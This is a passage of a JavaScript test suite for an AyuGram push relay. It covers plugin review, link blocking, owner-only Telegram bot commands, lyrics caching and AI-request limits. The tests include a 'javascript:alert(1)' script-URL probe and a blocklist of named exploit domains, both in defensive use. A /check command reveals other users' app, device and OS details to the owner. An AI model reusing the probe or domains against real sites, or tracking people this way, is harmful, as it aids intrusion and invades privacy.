    assert.equal((await call('/api/plugins/echo-tools')).status, 404);
    await marketObject.fetch(new Request('https://market.ayugram.invalid/sweep', { method: 'POST', body: JSON.stringify({}) }));
    const sizes = [...marketObject.state.storage.data].filter(([key]) => key.startsWith('bm:')).reduce((sum, [, value]) => sum + value.size, 0);
    assert.equal(marketObject.state.storage.data.get('bytes'), sizes, 'Stored bytes match the blobs that are left');
    const direct = async (path, input) => { const response = await marketObject.fetch(new Request('https://market.ayugram.invalid' + path, { method: 'POST', body: JSON.stringify(input || {}) })); return { status: response.status, body: await response.json() }; };
    const store = marketObject.state.storage.data;
    const header = (name, extra) => '// ==Plugin==\n// @name ' + name + '\n// @version 1.0\n' + (extra || '') + '// ==/Plugin==\nwg.ui.toast("hi");\n';
    await verify('3101');
    await verify('3102');
    const details = { description: 'A harmless plugin for the hardening checks', author: { name: 'First Name', username: 'first_name' } };
    const firstTry = await submit('3101', header('Draft One'), { name: 'Draft One', ...details });
    assert.equal(firstTry.status, 200, JSON.stringify(firstTry.body));
    assert.equal((await call('/u/3101')).status, 404, 'An author with nothing published has no public page');
    assert.equal((await call('/api/authors/3101')).status, 404);
    await press('MR:' + firstTry.body.submission.sid + ':spam');
    assert.equal(store.has('p:draft-one'), false, 'A rejected first submission does not keep the plugin id reserved');
    const taken = await submit('3102', header('Draft One'), { name: 'Draft One', ...details });
    assert.equal(taken.status, 200, 'Another author can use the id after the rejection');
    await press('MA:' + taken.body.submission.sid);
    assert.equal((await (await call('/api/plugins/draft-one')).json()).plugin.author.name, 'First Name');
    const renamed = await submit('3102', header('Draft One').replace('1.0', '1.1'), { name: 'Draft One', description: details.description, author: { name: 'Telegram Support', username: 'telegram' } });
    assert.equal(renamed.status, 200, JSON.stringify(renamed.body));
    assert.equal((await (await call('/api/plugins/draft-one')).json()).plugin.author.name, 'First Name', 'A new author name is not shown before the update is reviewed');
    assert.equal((await (await call('/api/authors/3102')).json()).author.name, 'First Name');
    const counted = async (init) => { await call('/api/plugins/draft-one/download', { headers: { 'cf-connecting-ip': '198.51.100.' + (200 + Math.floor(Math.random() * 50)), ...((init && init.headers) || {}) }, method: (init && init.method) || 'GET' }); return store.get('p:draft-one').downloads || 0; };
    const baseline = store.get('p:draft-one').downloads || 0;
    assert.equal(await counted({ method: 'HEAD', headers: { 'cf-connecting-ip': '203.0.113.201' } }), baseline, 'HEAD requests are not downloads');
    assert.equal(await counted({ headers: { 'cf-connecting-ip': '203.0.113.202', range: 'bytes=10-20' } }), baseline, 'A range from the middle is not a download');
    assert.equal(await counted({ headers: { 'cf-connecting-ip': '203.0.113.203' } }), baseline + 1);
    const ranged = await call('/api/plugins/draft-one/download', { headers: { range: 'bytes=3-9' } });
    assert.equal(ranged.status, 206);
    assert.equal(ranged.headers.get('content-length'), '7');
    const whole = new Uint8Array(await (await call('/api/plugins/draft-one/download')).arrayBuffer());
    assert.deepEqual(new Uint8Array(await ranged.arrayBuffer()), whole.slice(3, 10), 'Ranges return exactly the requested bytes');
    const headOnly = await call('/api/plugins/draft-one/download', { method: 'HEAD' });
    assert.equal(headOnly.headers.get('content-length'), String(whole.length));
    assert.equal((await submit('3101', header('Bad Version', '').replace('1.0', '1.0 beta\u00e9'), { name: 'Bad Version', ...details })).body.reason, 'bad_version');
    assert.equal((await submit('3101', header('Bad Domains', '// @permissions network.client\n// @domains ' + Array.from({ length: 25 }, (_, n) => 'h' + n + '.example.com').join(', ') + '\n'), { name: 'Bad Domains', ...details })).body.reason, 'bad_domains');
    assert.equal((await submit('3101', header('Odd Domain', '// @permissions network.client\n// @domains api.example.com:8080\n'), { name: 'Odd Domain', ...details })).body.reason, 'bad_domains');
    const pendingA = await submit('3101', header('Ban Me'), { name: 'Ban Me', ...details });
    assert.equal(pendingA.status, 200, JSON.stringify(pendingA.body));
    const bytesBefore = store.get('bytes');
    await direct('/ban-author', { id: '3101' });
    assert.equal(store.get('s:' + pendingA.body.submission.sid).status, 'rejected', 'Banning an author closes the waiting submissions');
    assert.ok(store.get('bytes') < bytesBefore, 'and frees their files');
    assert.equal(store.has('p:ban-me'), false);
    assert.equal((await direct('/decide', { sid: renamed.body.submission.sid, action: 'approve' })).status, 200);
    await direct('/ban-author', { id: '3102' });
    assert.equal((await direct('/restore', { slug: 'draft-one' })).body.error, 'author_blocked', 'A banned author is not published again by a stale button');
    const blocked = await submit('3101', header('After Ban'), { name: 'After Ban', ...details });
    assert.equal(blocked.status, 403);
    await direct('/unban-author', { id: '3101' });
    await direct('/unban-author', { id: '3102' });
    store.set('bm:00000000000000aa', { mime: 'image/png', slug: 'gone', size: 5, chunks: 1, time: Date.now() - 7200000 });
    store.set('bc:00000000000000aa:0', new Uint8Array(5).buffer);
    store.set('bytes', store.get('bytes') + 5);
    store.set('s:00000000000000bb', { sid: '00000000000000bb', slug: 'old', authorId: '9', status: 'superseded', decidedAt: Date.now() - 100 * 86400000, blobsKept: false });
    const tidied = await direct('/sweep', { tidy: true });
    assert.deepEqual([tidied.body.pruned, tidied.body.orphans], [1, 1], 'Old closed submissions and files nobody points at are removed');
    assert.equal(store.has('bm:00000000000000aa'), false);
    const leftover = [...store].filter(([key]) => key.startsWith('bm:')).reduce((sum, [, value]) => sum + value.size, 0);
    assert.equal(store.get('bytes'), leftover);
    for (let n = 0; n < 6; n += 1) {
      store.set('s:10000000000000' + String(n).padStart(2, '0'), { sid: '10000000000000' + String(n).padStart(2, '0'), slug: 'wait-' + n, authorId: '3101', status: 'pending', createdAt: Date.now() });
    }
    const full = await submit('3101', header('One More'), { name: 'One More', ...details });
    assert.deepEqual([full.status, full.body.reason], [429, 'too_many_pending'], 'One author cannot park submissions without bound');
    const longDomains = await unpackPlugin(enc.encode(header('Wide', '// @permissions network.client\n// @domains ' + Array.from({ length: 20 }, (_, n) => 'a'.repeat(60) + n + '.' + 'b'.repeat(30) + '.example.com').join(', ') + '\n')), 'wide.js');
    assert.equal(longDomains.info.domains.length, 20);
    console.log('push relay: plugin marketplace checks code, waits for the owner, publishes updates only after review');
  } finally {
    globalThis.fetch = real;
  }
}

async function testLinks() {
  const { hostHash, normalizeHost } = await import('./links.js');
  const data = new Map();
  const storage = {
    async get(k) { return data.get(k); },
    async put(k, v) { data.set(k, v); },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const env = { STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h' };
  const check = async (host) => {
    const hash = await hostHash(normalizeHost(host));
    const response = await worker.fetch(new Request('https://relay.example/links/check?p=' + hash.slice(0, 8), { headers: { 'cf-connecting-ip': '203.0.113.50' } }), env);
    assert.equal(response.status, 200);
    return (await response.json()).hashes.includes(hash);
  };
  assert.equal(normalizeHost('https://WWW.Snapshare.Chat:443/x?y'), 'snapshare.chat');
  assert.equal(normalizeHost('javascript:alert(1)'), '');
  assert.ok(await check('snapshare.chat'), 'Known exploit domains are flagged');
  assert.ok(await check('static.cdncounter.net'));
  assert.ok(!(await check('telegram.org')), 'Ordinary domains are not flagged');
  const real = globalThis.fetch;
  const telegram = [];
  globalThis.fetch = async (url, init) => { telegram.push({ url: String(url), json: init && init.body ? JSON.parse(init.body) : null }); return new Response('{"ok":true}'); };
  try {
    const hook = (text, from = 1272887902) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify({ message: { from: { id: from }, chat: { id: from }, text } }) }), env);
    await hook('/blocklink https://evil-sample.example/path');
    assert.ok(await check('evil-sample.example'), 'The owner can add a domain from the bot');
    await hook('/blocklink other-sample.example', 555);
    assert.ok(!(await check('other-sample.example')), 'Only the owner can add domains');
    await hook('/links');
    assert.ok(telegram.some((item) => item.json && String(item.json.text).includes('evil-sample.example')));
    await hook('/unblocklink evil-sample.example');
    assert.ok(!(await check('evil-sample.example')), 'The owner can remove a domain');
  } finally {
    globalThis.fetch = real;
  }
  const bad = await worker.fetch(new Request('https://relay.example/links/check?p=xyz', { headers: { 'cf-connecting-ip': '203.0.113.50' } }), env);
  assert.equal(bad.status, 400);
  const ip = await (await worker.fetch(new Request('https://relay.example/links/ip', { headers: { 'cf-connecting-ip': '198.51.100.4', 'cf-ipcountry': 'UA' } }), env)).json();
  assert.deepEqual(ip, { ip: '198.51.100.4', country: 'UA' }, 'The client learns its own address and country');
  let limited = 0;
  for (let i = 0; i < 80; i += 1) {
    const response = await worker.fetch(new Request('https://relay.example/links/ip', { headers: { 'cf-connecting-ip': '198.51.100.99' } }), env);
    limited += response.status === 429 ? 1 : 0;
  }
  assert.ok(limited > 0, 'Link checks are rate limited per address');
  console.log('push relay: link checks flag known exploit domains by hash prefix, the owner manages the list');
}

async function testCheck() {
  const data = new Map();
  const storage = {
    async get(k) { if (Array.isArray(k)) { return new Map(k.map((key) => [key, data.get(key)])); } return data.get(k); },
    async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort()); },
  };
  const object = new Stats({ storage });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const owner = 1272887902;
  const env = { STATS, REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: String(owner), REPORT_WEBHOOK_SECRET: 'h', REPORT_BOT_USERNAME: 'ayupdates_bot' };
  const now = Date.now();
  await object.fetch(new Request('https://stats.ayugram.invalid/ping', { method: 'POST', body: JSON.stringify({ id: 'install-check-1', build: 228401, variant: 'custom', source: 'sideload', status: 'official', country: 'UA', device: 'iPhone17,1', os: '26.1', accounts: [await accountHash('777')], seen: now }) }));
  data.set('r:000000000000001:install-x:abcdefabcdef', { rid: 'abcdefabcdef', id: 'install-x', target: '888', targetName: 'Scam Guy @scammer_guy', time: now });
  const real = globalThis.fetch;
  let sent = [];
  globalThis.fetch = async (url, init) => { sent.push(init && init.body ? JSON.parse(init.body) : null); return new Response('{"ok":true}'); };
  const hook = async (message) => {
    sent = [];
    await worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify({ message: { message_id: 5, ...message } }) }), env);
    return sent.filter((body) => body && typeof body.text === 'string');
  };
  const dm = (text, extra = {}) => hook({ from: { id: owner, first_name: 'Mapix' }, chat: { id: owner, type: 'private' }, text, ...extra });
  try {
    let out = await dm('/check 777');
    assert.equal(out.length, 1);
    assert.ok(out[0].text.includes('✅ установлен (1 устр.)') && out[0].text.includes('сборка 228401'), 'A user with AyuGram is found by ID with install details');
    out = await dm('/check 999');
    assert.ok(out[0].text.includes('AyuGram: ❌ не найден'), 'A user without AyuGram is reported as not found');
    out = await dm('/check');
    assert.ok(out[0].text.includes('ID ' + owner) && out[0].text.includes('❌'), 'Plain /check checks the sender');
    out = await dm('привет', { forward_origin: { type: 'user', sender_user: { id: 777, first_name: 'Vasya', username: 'vasya' }, date: 1 } });
    assert.ok(out[0].text.includes('Vasya @vasya') && out[0].text.includes('✅'), 'A forwarded message is checked by its author');
    out = await dm('привет', { forward_origin: { type: 'hidden_user', sender_user_name: 'Hidden', date: 1 } });
    assert.ok(out[0].text.includes('скрыл аккаунт'), 'A hidden forward explains why it cannot be checked');
    out = await dm('/badge 424242', { forward_origin: { type: 'user', sender_user: { id: 777, first_name: 'Vasya', username: 'vasya' }, date: 1 } });
    assert.ok(out.length === 1 && out[0].text.includes('Vasya @vasya') && !out.some((item) => item.text.includes('Бейдж выдан')), 'A forwarded message never runs as an owner command');
    out = await dm('/badge 424242', { forward_origin: { type: 'channel', chat: { id: -1001, type: 'channel' }, message_id: 1, date: 1 } });
    assert.ok(!out.some((item) => item.text.includes('Бейдж выдан')), 'A forwarded channel post never runs as an owner command');
    out = await dm('/check @scammer_guy');
    assert.ok(out[0].text.includes('ID 888'), 'A username from a past report resolves to its ID');
    out = await dm('/check @nobody_here');
    assert.ok(out[0].text.includes('ID не нашёл'), 'An unknown username explains what to do instead');
    out = await hook({ from: { id: owner }, chat: { id: -100123, type: 'supergroup' }, text: '/check@ayupdates_bot', reply_to_message: { message_id: 4, from: { id: 777, first_name: 'Vasya' }, chat: { id: -100123 }, text: 'hi' } });
    assert.equal(out.length, 2);
    assert.equal(out[0].chat_id, -100123);
    assert.ok(out[0].text.startsWith('✅ Vasya: AyuGram установлен') && !out[0].text.includes('сборка'), 'A group only gets the short answer');
    assert.equal(String(out[1].chat_id), String(owner));
    assert.ok(out[1].text.includes('сборка 228401'), 'The details go to the owner privately');
    out = await hook({ from: { id: owner }, chat: { id: -100123, type: 'supergroup' }, text: '/check@other_bot', reply_to_message: { message_id: 4, from: { id: 777 }, chat: { id: -100123 }, text: 'hi' } });
    assert.equal(out.length, 0, 'A command for another bot is ignored');
    out = await hook({ from: { id: 555 }, chat: { id: 555, type: 'private' }, text: '/check 777' });
    assert.equal(out.length, 0, 'Only the owner can check');
  } finally {
    globalThis.fetch = real;
  }
  console.log('push relay: /check shows whether a person has AyuGram by ID, reply, forward or a reported username');
}

{
  const { pickSearchResult, lyricsCacheKey } = await import('./lyrics.js');
  assert.equal(pickSearchResult([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'exact', duration: 213.5 }], 213.0), '4cOdK2wGLETKBW3PvgPWqT');
  assert.equal(pickSearchResult([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'version', duration: 213.5 }], 213.0), null);
  assert.equal(pickSearchResult([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'exact', duration: 300.0 }], 213.0), null);
  assert.equal(pickSearchResult([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'likely', duration: 213.2 }], 213.0), '4cOdK2wGLETKBW3PvgPWqT');
  assert.equal(lyricsCacheKey(new URL('https://x/lyrics?spotify=4cOdK2wGLETKBW3PvgPWqT')), 'https://relay.cache/lyrics/s2/4cOdK2wGLETKBW3PvgPWqT');
  assert.equal(pickSearchResult([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'exact', duration: 200.0 }], 165.0, true), '4cOdK2wGLETKBW3PvgPWqT');
  assert.equal(pickSearchResult([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'exact', duration: 400.0 }], 165.0, true), null);
  const { pickSearchMatch, primaryArtist, isCommunityLyrics } = await import('./lyrics.js');
  assert.equal(isCommunityLyrics({ source: 'apple_music' }), false);
  assert.equal(isCommunityLyrics({ source: 'spotify' }), false);
  assert.equal(isCommunityLyrics({ source: 'spicy_lyrics' }), true);
  assert.deepEqual(pickSearchMatch([{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'exact', duration: 200.0 }], 165.0, true), { id: '4cOdK2wGLETKBW3PvgPWqT', duration: 200.0 });
  assert.equal(primaryArtist('MORGENSHTERN, Kizaru & Big Baby Tape'), 'MORGENSHTERN');
  assert.notEqual(lyricsCacheKey(new URL('https://x/lyrics?title=a&duration=100&tempo=1')), lyricsCacheKey(new URL('https://x/lyrics?title=a&duration=100')));
  const off = await worker.fetch(new Request('https://x/lyrics?spotify=4cOdK2wGLETKBW3PvgPWqT'), {}, { waitUntil() {} });
  assert.equal(off.status, 503);
  const realFetch = globalThis.fetch;
  globalThis.fetch = async (input) => {
    const target = String(input);
    if (target.includes('/v1/tracks/search')) {
      return new Response(JSON.stringify({ Body: { results: [{ id: '4cOdK2wGLETKBW3PvgPWqT', tier: 'exact', duration: 213.5 }] } }), { status: 200 });
    }
    if (target.includes('/v1/lyrics/4cOdK2wGLETKBW3PvgPWqT')) {
      return new Response(JSON.stringify({ Body: { Type: 'Line', Content: [], source: 'spotify', id: '4cOdK2wGLETKBW3PvgPWqT', ids: { spotify: '4cOdK2wGLETKBW3PvgPWqT' } } }), { status: 200 });
    }
    return new Response('{}', { status: 404 });
  };
  try {
    const found = await worker.fetch(new Request('https://x/lyrics?title=Never%20Gonna&artist=Rick&duration=213'), { SPICY_LYRICS_SECRET_KEY: 'k' }, { waitUntil() {} });
    assert.equal(found.status, 200);
    assert.equal(found.headers.get('cache-control'), 'public, max-age=21600');
    assert.equal((await found.json()).Body.source, 'spotify');
  } finally {
    globalThis.fetch = realFetch;
  }
  console.log('lyrics ok');
}
assert.equal(isSilentPush({ loc_key: 'MESSAGE_TEXT', custom: { msg_id: '1', silent: '1' } }), true);
assert.equal(isSilentPush({ loc_key: 'MESSAGE_TEXT', silent: 1, custom: { msg_id: '1' } }), true);
assert.equal(isSilentPush({ loc_key: 'MESSAGE_TEXT', custom: { msg_id: '1' } }), false);
assert.equal(isSilentPush(null), false);
console.log('silent push ok');

await testLookup();
async function testLookup() {
  const env = { REPORT_BOT_TOKEN: '123:abc', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'hook-secret', REPORT_BOT_USERNAME: 'relay_test_bot' };
  const calls = [];
  const known = { '42': { id: 42, type: 'private', first_name: 'Ann', last_name: 'Lee', username: 'annlee' } };
  let refuseMention = false;
  const realFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    const method = String(url).split('/').pop();
    const body = JSON.parse(init.body);
    calls.push({ method, body });
    if (method === 'getChat') {
      const chat = known[String(body.chat_id)];
      return chat ? Response.json({ ok: true, result: chat }) : Response.json({ ok: false, description: 'Bad Request: chat not found' }, { status: 400 });
    }
    if (method === 'answerInlineQuery' && refuseMention && body.results[0] && body.results[0].input_message_content.entities) {
      return Response.json({ ok: false }, { status: 400 });
    }
    return Response.json({ ok: true, result: true });
  };
  const inline = (query, from = 1272887902) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'hook-secret' }, body: JSON.stringify({ inline_query: { id: 'iq', from: { id: from }, query } }) }), env);
  const last = () => calls.filter((call) => call.method === 'answerInlineQuery').pop().body;
  try {
    await inline('42');
    const found = last();
    assert.equal(found.results.length, 1);
    assert.equal(found.is_personal, true);
    assert.equal(found.cache_time, 0);
    const entity = found.results[0].input_message_content.entities[0];
    assert.equal(entity.type, 'text_mention');
    assert.equal(entity.user.id, 42);
    assert.equal(entity.length, 'Ann Lee'.length);
    assert.ok(found.results[0].description.includes('@annlee'));
    await inline('ID42');
    assert.equal(last().results.length, 1, 'An ID prefix is accepted');
    await inline('99');
    assert.equal(last().results.length, 0, 'An unknown user gets no result');
    await inline('hello');
    assert.equal(last().results.length, 0, 'Text that is not an ID gets no result');
    calls.length = 0;
    await inline('42', 555);
    assert.equal(last().results.length, 0, 'Lookups are for the owner unless opened to everyone');
    assert.ok(!calls.some((call) => call.method === 'getChat'), 'A refused lookup asks Telegram nothing');
    await worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'hook-secret' }, body: JSON.stringify({ inline_query: { id: 'iq', from: { id: 555 }, query: '42' } }) }), { ...env, LOOKUP_PUBLIC: '1' });
    assert.equal(last().results.length, 1, 'LOOKUP_PUBLIC opens lookups to everyone');
    refuseMention = true;
    await inline('42');
    const plain = last();
    assert.equal(plain.results.length, 1, 'A refused mention still answers with the name');
    assert.equal(plain.results[0].input_message_content.entities, undefined);
    refuseMention = false;
    calls.length = 0;
    await inline('42', 1272887902);
    const forged = await worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'wrong' }, body: JSON.stringify({ inline_query: { id: 'iq', from: { id: 1272887902 }, query: '42' } }) }), env);
    assert.equal(forged.status, 403, 'The webhook secret is still required');
    const name = await worker.fetch(new Request('https://relay.example/lookup/bot'), env);
    assert.equal(name.status, 200);
    assert.deepEqual(await name.json(), { username: 'relay_test_bot' });
  } finally {
    globalThis.fetch = realFetch;
  }
}
console.log('lookup by id ok');

await testRelayHardening();
async function testRelayHardening() {
  const { guideWithin } = await import('./worker.js');
  const { GUIDE } = await import('./guide.js');
  const { readCapped } = await import('./memcache.js');
  const realFetch = globalThis.fetch;
  const post = (path, body, env, ip, headers) => worker.fetch(new Request('https://relay.example' + path, { method: 'POST', body, headers: { ...(ip ? { 'cf-connecting-ip': ip } : {}), ...(headers || {}) } }), env || {});
  const id = await activityId('HARDENKEY1');
  const presenceCalls = [];
  const PRESENCE = { idFromName(name) { return name; }, get(name) { return { fetch: async (url, init) => { presenceCalls.push([name, new URL(url).pathname, init && init.body]); return new Response(new URL(url).pathname === '/quota' ? 'ok' : '[]'); } }; } };
  assert.equal((await post('/active/' + id, 'x'.repeat(100000), { PRESENCE })).status, 413, 'Heartbeats with a large body are refused');
  assert.equal(presenceCalls.length, 0);
  assert.equal((await post('/active/' + id, '90|7', { PRESENCE })).status, 200);
  assert.deepEqual(presenceCalls.pop().slice(1), ['/', '90|7']);
  assert.equal((await post('/deleted/' + id, JSON.stringify({ barkKey: 'HARDENKEY1', ack: ['x'.repeat(100000)] }), { PRESENCE })).status, 400, 'Oversized acknowledgements are refused');
  assert.equal((await post('/seen/' + id, JSON.stringify({ barkKey: 'HARDENKEY1', chat: 'user1', pad: 'x'.repeat(10000) }), { PRESENCE })).status, 400);
  assert.equal((await post('/shown/' + id, JSON.stringify({ barkKey: 'HARDENKEY1' }), { PRESENCE })).status, 200);
  assert.equal(await readCapped(new Request('https://x/', { method: 'POST', body: 'x'.repeat(5000) }), 4096), null, 'The capped reader stops at the limit');
  assert.equal((await readCapped(new Request('https://x/', { method: 'POST', body: 'abc' }), 4096)).length, 3);
  assert.equal((await worker.fetch(new Request('https://relay.example/test/%E0%A4%A'), {})).status, 400, 'A broken escape in the test key is a bad request');

  presenceCalls.length = 0;
  for (const [path, body, env] of [['/ai', '{}', { GROQ_API_KEY: 'k', PRESENCE }], ['/ai', 'x'.repeat(4500000), { GROQ_API_KEY: 'k', PRESENCE }], ['/ai/image', '{}', { GEMINI_API_KEY: 'k', PRESENCE }], ['/ai/image', 'null', { GEMINI_API_KEY: 'k', PRESENCE }], ['/ai/transcribe', '', { GROQ_API_KEY: 'k', PRESENCE }]]) {
    const refused = await post(path, body, env, '203.0.113.' + (50 + presenceCalls.length));
    assert.ok([400, 413].includes(refused.status), path + ' ' + refused.status);
  }
  assert.equal(presenceCalls.filter((call) => call[1] === '/quota').length, 0, 'Requests that fail validation do not use up the daily quota');

  const upstream = [];
  try {
    globalThis.fetch = async (input, init) => {
      upstream.push({ url: String(input), body: init && typeof init.body === 'string' ? init.body : '' });
      return Response.json({ choices: [{ message: { content: 'Answer' } }] });
    };
    const long = (letter) => letter.repeat(12000);
    const history = [{ role: 'system', content: 's'.repeat(24000) }, { role: 'user', content: long('a') }, { role: 'assistant', content: long('b') }, { role: 'user', content: long('c') }, { role: 'assistant', content: long('d') }, { role: 'user', content: 'NEWEST QUESTION' }];
    const answered = await post('/ai', JSON.stringify({ messages: history }), { GROQ_API_KEY: 'k' }, '203.0.113.10');
    assert.equal(answered.status, 200);
    const sentMessages = JSON.parse(upstream[upstream.length - 1].body).messages;
    assert.equal(sentMessages[sentMessages.length - 1].content, 'NEWEST QUESTION', 'The newest question always reaches the model');
    assert.ok(!sentMessages.some((item) => item.content === long('a')), 'The oldest messages are dropped first');
    assert.ok(sentMessages.reduce((sum, item) => sum + String(item.content).length, 0) < 64000);

    upstream.length = 0;
    const proHistory = [{ role: 'user', content: 'a'.repeat(6000) }, { role: 'assistant', content: 'b'.repeat(6000) }, { role: 'user', content: 'c'.repeat(6000) }, { role: 'assistant', content: 'd'.repeat(6000) }, { role: 'user', content: 'PRO QUESTION' }];
    globalThis.fetch = async (input, init) => {
      upstream.push({ url: String(input), body: init && typeof init.body === 'string' ? init.body : '' });
      return Response.json({ content: [{ type: 'text', text: 'Answer' }], usage: {} });
    };
    const pro = await post('/ai/pro', JSON.stringify({ messages: proHistory }), { PRO_ENABLED: '1', PRO_API_KEY: 'k' }, '203.0.113.11');
    assert.equal(pro.status, 200);
    const proMessages = JSON.parse(upstream[upstream.length - 1].body).messages;
    assert.equal(proMessages[proMessages.length - 1].content, 'PRO QUESTION');
    assert.equal(proMessages[0].role, 'user');

    upstream.length = 0;
    globalThis.fetch = async (input, init) => {
      upstream.push({ url: String(input), body: init && typeof init.body === 'string' ? init.body : '' });
      return Response.json({ choices: [{ message: { content: 'Answer' } }] });
    };
    const mark = 'Reference about the AyuGram app, use it only for questions about the app:\n';
    const tail = '\n\nWhen the user asks where an AyuGram feature is, always give the exact ayugram:// link.';
    const system = 'You are an assistant.\n\n' + mark + GUIDE.slice(0, 60000) + tail;
    const guided = JSON.stringify({ messages: [{ role: 'system', content: system }, { role: 'user', content: 'where is call recording in ayugram' }] });
    assert.equal((await post('/ai', guided, { GROQ_API_KEY: 'k' }, '203.0.113.12')).status, 200);
    const compact = JSON.parse(upstream[upstream.length - 1].body).messages.filter((item) => item.role === 'system').map((item) => item.content).join('\n');
    assert.ok(compact.includes('Deep links:') && compact.includes(tail), 'The trimmed reference keeps the link index and the closing instruction');
    assert.ok(compact.length < 26000, String(compact.length));
    upstream.length = 0;
    assert.equal((await post('/ai', guided, { GEMINI_API_KEY: 'k' }, '203.0.113.13')).status, 200);
    const lastLine = GUIDE.trim().split('\n').pop();
    const wholeSeen = upstream.filter((item) => item.body.startsWith('{')).map((item) => JSON.parse(item.body).messages || []).some((list) => list.some((item) => typeof item.content === 'string' && item.content.includes(mark) && item.content.includes(lastLine) && item.content.includes(tail)));
    assert.ok(wholeSeen, 'Models with a large context get the whole current reference from the relay');
    assert.ok(guideWithin(20000).length <= 20000 && guideWithin(20000).includes('Deep links:'));
    assert.equal(guideWithin(1000000), GUIDE);

    let lyricCalls = 0;
    globalThis.fetch = async (input) => {
      const target = String(input);
      if (target.includes('/v1/lyrics/')) {
        lyricCalls += 1;
        return new Response(JSON.stringify({ Body: { Type: 'Line', Content: [], source: 'spotify', id: '3n3Ppam7vgaVa1iaRUc9Lp', ids: { spotify: '3n3Ppam7vgaVa1iaRUc9Lp' } } }), { status: 200 });
      }
      return new Response('{}', { status: 404 });
    };
    const lyricEnv = { SPICY_LYRICS_SECRET_KEY: 'k' };
    const edgeCaches = globalThis.caches;
    globalThis.caches = undefined;
    const firstLyrics = await worker.fetch(new Request('https://x/lyrics?spotify=3n3Ppam7vgaVa1iaRUc9Lp'), lyricEnv, { waitUntil() {} });
    assert.equal(firstLyrics.status, 200);
    await firstLyrics.text();
    await new Promise((resolve) => setTimeout(resolve, 20));
    const before = lyricCalls;
    const secondLyrics = await worker.fetch(new Request('https://x/lyrics?spotify=3n3Ppam7vgaVa1iaRUc9Lp'), lyricEnv, { waitUntil() {} });
    assert.equal(secondLyrics.status, 200);
    globalThis.caches = edgeCaches;
    assert.equal(lyricCalls, before, 'Lyrics are cached through the shared cache, not only on the edge');
  } finally {
    globalThis.fetch = realFetch;
  }

  const data = new Map();
  let alarmAt = null;
  let wiped = 0;
  const storage = {
    async get(k) { return data.get(k); },
    async put(k, v) { data.set(k, v); },
    async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
    async list({ prefix, limit }) { return new Map([...data].filter(([k]) => k.startsWith(prefix)).sort().slice(0, limit || Infinity)); },
    async getAlarm() { return alarmAt; },
    async setAlarm(time) { alarmAt = time; },
    async deleteAll() { data.clear(); wiped += 1; },
  };
  const stash = new Presence({ storage });
  const put = (n) => stash.fetch(new Request('https://presence.ayugram.invalid/stash', { method: 'POST', body: JSON.stringify({ id: 'user1m' + n, iv: 'iv', data: 'data' }) }));
  await put(1);
  assert.ok(alarmAt > Date.now(), 'Stashing a message schedules a cleanup');
  for (let n = 2; n <= 2100; n += 1) {
    await put(n);
  }
  assert.ok([...data.keys()].filter((key) => key.startsWith('m:')).length <= 2050, 'One subscription cannot stash without bound');
  for (const [key, value] of data) {
    if (key.startsWith('m:')) {
      value.t = Date.now() - 3 * 86400000;
    }
  }
  alarmAt = null;
  await stash.alarm();
  assert.equal([...data.keys()].filter((key) => key.startsWith('m:')).length, 0, 'The cleanup removes expired messages');
  assert.equal(wiped, 1, 'An idle subscription object is emptied');
  await put(5000);
  await stash.fetch(new Request('https://presence.ayugram.invalid/', { method: 'POST', body: '120|1' }));
  for (const value of data.values()) {
    if (value && value.t) {
      value.t = Date.now() - 3 * 86400000;
    }
  }
  await stash.alarm();
  assert.equal(wiped, 1, 'An object of an open app is kept');
  assert.ok(alarmAt > Date.now());

  const previousCaches = globalThis.caches;
  globalThis.caches = { default: { async match() { throw new Error('No Cache was configured'); }, async put(request, response) { await response.arrayBuffer(); throw new Error('No Cache was configured'); }, async delete() { throw new Error('No Cache was configured'); } } };
  try {
    const { sharedCache, cacheStats } = await import('./memcache.js?fresh=1');
    const cache = sharedCache();
    await cache.put('https://cache.test/first', new Response('first', { headers: { 'cache-control': 'max-age=60' } }));
    assert.equal(await (await cache.match('https://cache.test/first')).text(), 'first', 'The first write after a start survives a missing edge cache');
    const blob = 'x'.repeat(250000);
    for (let n = 0; n < 400; n += 1) {
      await cache.put('https://cache.test/blob/' + n, new Response(blob, { headers: { 'cache-control': 'max-age=60' } }));
    }
    assert.ok(cacheStats().bytes <= 67108864, 'The memory cache is bounded by bytes');
    assert.equal((await (await cache.match('https://cache.test/blob/399')).text()).length, blob.length);
    assert.ok((await cache.match('https://cache.test/blob/0')) === undefined, 'The oldest entries are evicted');
    assert.ok(cacheStats().entries > 200);
  } finally {
    globalThis.caches = previousCaches;
  }
  console.log('relay hardening ok');
}

await testStatsHardening();
async function testStatsHardening() {
